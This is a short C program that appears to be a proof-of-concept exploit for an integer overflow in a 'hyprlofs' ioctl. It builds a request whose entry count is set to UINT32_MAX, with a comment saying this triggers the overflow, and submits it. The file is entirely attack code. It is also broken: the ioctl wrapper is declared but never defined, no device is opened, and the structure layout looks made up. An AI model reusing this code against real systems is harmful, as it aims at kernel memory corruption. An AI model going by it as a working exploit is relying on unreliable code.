#include <stdio.h>
#include <stdint.h>
#include <string.h>

#define MAX_ENTRIES 1024

struct hyprlofs_entry {
    uint32_t length;
    char name[256];
};

struct hyprlofs_ioctl {
    uint32_t num_entries;
    struct hyprlofs_entry entries[MAX_ENTRIES];
};

int hyprlofs_ioctl(int cmd, struct hyprlofs_ioctl *arg);

int main() {
    struct hyprlofs_ioctl ioctl_arg;
    ioctl_arg.num_entries = UINT32_MAX; // This will trigger the overflow
    memset(ioctl_arg.entries, 0, sizeof(ioctl_arg.entries));

    int result = hyprlofs_ioctl(0x1, &ioctl_arg);
    if (result < 0) {
        printf("Error: %d\n", result);
    } else {
        printf("Success\n");
    }
    return 0;
}
